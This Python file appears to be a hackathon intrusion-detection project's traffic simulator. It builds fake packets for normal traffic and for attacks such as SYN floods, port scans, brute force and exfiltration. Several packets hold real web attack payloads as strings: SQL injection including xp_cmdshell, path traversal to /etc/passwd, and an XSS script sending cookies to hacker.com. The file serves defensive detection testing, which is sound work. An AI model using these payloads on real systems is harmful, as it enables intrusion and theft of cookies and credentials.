"""
Autonomous Network Intrusion Detection System (ANIDS) - Traffic Simulator & Attack Injector
Team: QUADCORE | AAROHAN 2.0 - Innovative Challenge
"""

import os
import random
import threading
import time
import uuid
from typing import Optional
from core.models import PacketEvent
from core.packet_engine import PacketEngine

class TrafficSimulator:
    def __init__(self, engine: PacketEngine):
        self.engine = engine
        self.is_running = False
        self.thread: Optional[threading.Thread] = None

        # Corporate Network Topology
        self.internal_hosts = [
            "192.168.1.10", "192.168.1.15", "192.168.1.22",
            "192.168.1.50", # Main Web/App Server
            "192.168.1.75", # Internal Database
            "10.0.1.5", "10.0.1.12", "10.0.2.8"
        ]
        self.external_destinations = [
            "142.250.190.46", # Google
            "1.1.1.1",        # Cloudflare DNS
            "151.101.1.69",   # Fastly CDN
            "52.216.14.8",    # AWS S3
            "13.107.42.16"    # Microsoft
        ]

    def start_background_stream(self):
        """Starts continuous normal enterprise network traffic generation."""
        if not self.is_running:
            self.is_running = True
            self.thread = threading.Thread(target=self._run_loop, daemon=True)
            self.thread.start()

    def stop_background_stream(self):
        self.is_running = False

    def _run_loop(self):
        while self.is_running:
            self.generate_normal_packet()
            time.sleep(random.uniform(0.04, 0.12))

    def generate_normal_packet(self):
        """Simulates clean business network operations (DNS, HTTPS, API calls)."""
        proto_choice = random.choices(["TCP", "UDP", "ICMP"], weights=[75, 20, 5])[0]
        src_ip = random.choice(self.internal_hosts)
        dst_ip = random.choice(self.external_destinations)
        now = time.time()
        pkt_id = f"PKT-{uuid.uuid4().hex[:8]}"

        if proto_choice == "TCP":
            dst_port = random.choice([80, 443, 8080, 8443])
            flags = random.choice(["PA", "A", "SA", "FA"])
            length = random.randint(120, 1420)
            payload = "GET /api/v1/telemetry HTTP/1.1\r\nHost: cloud.enterprise.internal\r\nAccept: application/json\r\n"
        elif proto_choice == "UDP":
            dst_port = random.choice([53, 123, 5353])
            flags = ""
            length = random.randint(64, 256)
            payload = "Standard DNS query response: query host.company.internal IN A"
        else: # ICMP
            dst_port = 0
            flags = ""
            length = 64
            payload = "Echo Request / Reply keepalive"

        packet = PacketEvent(
            id=pkt_id,
            timestamp=now,
            src_ip=src_ip,
            dst_ip=dst_ip,
            src_port=random.randint(49152, 65535),
            dst_port=dst_port,
            protocol=proto_choice,
            length=length,
            flags=flags,
            payload_sample=payload
        )
        self.engine.process_packet(packet)

    # ------------------ ATTACK SCENARIOS FOR LIVE DEMO ------------------

    def inject_syn_flood(self, attacker_ip: str = "203.0.113.88", count: int = 50):
        """Simulates rapid high-rate TCP SYN flood DoS attack."""
        def run():
            target_ip = "192.168.1.50"
            for _ in range(count):
                packet = PacketEvent(
                    id=f"ATK-SYN-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(1024, 65535),
                    dst_port=443,
                    protocol="TCP",
                    length=60,
                    flags="S",
                    payload_sample="TCP SYN Handshake Request [DDoS Flooding]"
                )
                self.engine.process_packet(packet)
                time.sleep(0.015)
        threading.Thread(target=run, daemon=True).start()

    def inject_port_scan(self, attacker_ip: str = "198.51.100.42"):
        """Simulates stealth Nmap-style TCP reconnaissance sweep."""
        def run():
            target_ip = "192.168.1.50"
            ports = [21, 22, 23, 25, 53, 80, 110, 135, 139, 443, 445, 1433, 3306, 3389, 8080, 8443]
            for p in ports:
                packet = PacketEvent(
                    id=f"ATK-SCAN-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(50000, 60000),
                    dst_port=p,
                    protocol="TCP",
                    length=54,
                    flags="S",
                    payload_sample=f"Port Probe probe port {p}"
                )
                self.engine.process_packet(packet)
                time.sleep(0.04)
        threading.Thread(target=run, daemon=True).start()

    def inject_brute_force(self, attacker_ip: str = "185.220.101.5", service: str = "SSH"):
        """Simulates automated credential dictionary brute-force."""
        def run():
            port = 22 if service == "SSH" else 21
            target_ip = "192.168.1.75"
            passwords = ["admin", "root", "123456", "password", "toor", "guest", "test", "master", "cisco", "super"]
            for pwd in passwords * 2:
                packet = PacketEvent(
                    id=f"ATK-BF-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(40000, 50000),
                    dst_port=port,
                    protocol="TCP",
                    length=140,
                    flags="PA",
                    payload_sample=f"AUTH ATTEMPT: USER=admin PASS={pwd} [Failed]"
                )
                self.engine.process_packet(packet)
                time.sleep(0.04)
        threading.Thread(target=run, daemon=True).start()

    def inject_sqli(self, attacker_ip: str = "45.33.32.156"):
        """Simulates web application SQL injection vulnerability exploit."""
        def run():
            target_ip = "192.168.1.50"
            sqli_payloads = [
                "GET /login?user=admin' OR '1'='1 HTTP/1.1",
                "POST /search HTTP/1.1\r\nPayload: 1' UNION SELECT username, password_hash, email FROM admin_users--",
                "GET /item?id=10 AND (SELECT * FROM (SELECT(SLEEP(5)))a) HTTP/1.1",
                "POST /api/exec HTTP/1.1\r\nPayload: '; EXEC xp_cmdshell('whoami');--"
            ]
            for p in sqli_payloads:
                packet = PacketEvent(
                    id=f"ATK-SQLI-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(52000, 58000),
                    dst_port=80,
                    protocol="TCP",
                    length=len(p) + 60,
                    flags="PA",
                    payload_sample=p
                )
                self.engine.process_packet(packet)
                time.sleep(0.08)
        threading.Thread(target=run, daemon=True).start()

    def inject_xss_traversal(self, attacker_ip: str = "185.190.141.2"):
        """Simulates stored XSS and directory path traversal attacks."""
        def run():
            target_ip = "192.168.1.50"
            payloads = [
                "POST /comment HTTP/1.1\r\n<script>document.location='http://hacker.com/steal?cookie='+document.cookie</script>",
                "GET /download?file=../../../../etc/passwd HTTP/1.1\r\nHost: enterprise.local",
                "GET /view?path=..\\..\\windows\\win.ini HTTP/1.1",
                "GET /admin HTTP/1.1\r\nUser-Agent: sqlmap/1.4.11#stable"
            ]
            for p in payloads:
                packet = PacketEvent(
                    id=f"ATK-WEB-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(51000, 59000),
                    dst_port=80,
                    protocol="TCP",
                    length=len(p) + 60,
                    flags="PA",
                    payload_sample=p
                )
                self.engine.process_packet(packet)
                time.sleep(0.08)
        threading.Thread(target=run, daemon=True).start()

    def inject_data_exfiltration(self, attacker_ip: str = "103.251.167.20"):
        """Simulates zero-day encrypted C2 covert data exfiltration (high Shannon entropy)."""
        def run():
            target_ip = "192.168.1.75"
            # Generate true high-entropy pseudo-random encrypted payload bytes (entropy > 7.5 bits/byte)
            for _ in range(12):
                rand_bytes = bytes(random.getrandbits(8) for _ in range(512))
                packet = PacketEvent(
                    id=f"ATK-EXFIL-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=random.randint(45000, 55000),
                    dst_port=8443,
                    protocol="TCP",
                    length=1400,
                    flags="PA",
                    payload_sample="[ENCRYPTED C2 BLOB] " + rand_bytes.hex()[:48] + "...",
                    raw_payload_bytes=rand_bytes,
                )
                self.engine.process_packet(packet)
                time.sleep(0.06)
        threading.Thread(target=run, daemon=True).start()

    def inject_icmp_flood(self, attacker_ip: str = "192.0.2.77", count: int = 35):
        """Simulates ICMP Ping Flood / oversized Ping of Death."""
        def run():
            target_ip = "192.168.1.50"
            for _ in range(count):
                packet = PacketEvent(
                    id=f"ATK-ICMP-{uuid.uuid4().hex[:6]}",
                    timestamp=time.time(),
                    src_ip=attacker_ip,
                    dst_ip=target_ip,
                    src_port=0,
                    dst_port=0,
                    protocol="ICMP",
                    length=1600,
                    flags="",
                    payload_sample="ICMP Echo Request [Oversized Flood Payload]"
                )
                self.engine.process_packet(packet)
                time.sleep(0.02)
        threading.Thread(target=run, daemon=True).start()
